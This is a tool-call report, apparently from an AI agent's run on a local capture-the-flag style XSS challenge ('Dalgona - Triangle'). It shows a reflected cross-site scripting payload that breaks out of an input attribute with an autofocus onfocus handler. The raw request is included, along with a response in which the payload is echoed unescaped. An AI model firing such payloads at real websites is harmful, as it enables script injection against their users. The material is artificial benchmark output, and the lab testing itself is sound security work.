# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MriLzQGDNlg3gIieVop5IVf4ZG
- **Identifier**: test_onfocus_payload

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: false
https: auto
max-body-size: 4096
max-requests: 100
method: GET
query:
    name: '" autofocus onfocus=alert(String.fromCharCode(88,83,83)) x="'
redirect-times: 3
runtime_id: 58ef5a12-84a0-4fca-a345-a0307d2ddb21
save-packet: true
timeout: 10
url: http://127.0.0.1:32960/page
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 954,
  "duration_ms": 226,
  "filter_reason": "",
  "filtered": false,
  "keyword": "",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "",
  "regexp_match_count": 0,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 200,
  "transport_error": null
}

OBSERVATIONS:
[info] request: GET http://127.0.0.1:32960/page
[info] request packet (260 bytes):
GET /page?name=%22+autofocus+onfocus%3Dalert%28String.fromCharCode%2888%2C83%2C83%29%29+x%3D%22 HTTP/1.1
Host: 127.0.0.1:32960
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] response: HTTP/1.0 200 OK (body size: 954)
[info] request packet [size:260], full request saved to file: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-request-2252663248.txt
[info] response packet [size:1130] saved to /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/temp/http-response-1106867132.txt
[info] response packet (1130 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 08:50:37 GMT
Content-Length: 954


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss12.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." > " autofocus onfocus=alert(String.fromCharCode(88,83,83)) x=">
                </form>
            </div>
        </div>
    </html>

[info] [form-endpoint hint] This response contains an HTML <form> / form-submit JS. The likely login/form fields are: [name]. Such form endpoints usually expect application/x-www-form-urlencoded (use post-params), NOT a JSON body — even when the API response is JSON. Verify the real encoding (e.g. via the page's JS) before sending.


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/11_session_20261201_58ef5/task_react-http12700132960the_main_goal_i-3MrhXdzx/tool_calls/14_do_http_request_test_onfocus_payload/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/11_session_20261201_58ef5/task_react-http12700132960the_main_goal_i-3MrhXdzx/tool_calls/14_do_http_request_test_onfocus_payload/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/11_session_20261201_58ef5/task_react-http12700132960the_main_goal_i-3MrhXdzx/tool_calls/14_do_http_request_test_onfocus_payload/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/11_session_20261201_58ef5/task_react-http12700132960the_main_goal_i-3MrhXdzx/tool_calls/14_do_http_request_test_onfocus_payload/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/11_session_20261201_58ef5/task_react-http12700132960the_main_goal_i-3MrhXdzx/tool_calls/14_do_http_request_test_onfocus_payload/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/11_session_20261201_58ef5/task_react-http12700132960the_main_goal_i-3MrhXdzx/tool_calls/14_do_http_request_test_onfocus_payload/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/11_session_20261201_58ef5/task_react-http12700132960the_main_goal_i-3MrhXdzx/tool_calls/14_do_http_request_test_onfocus_payload/manifest.json)
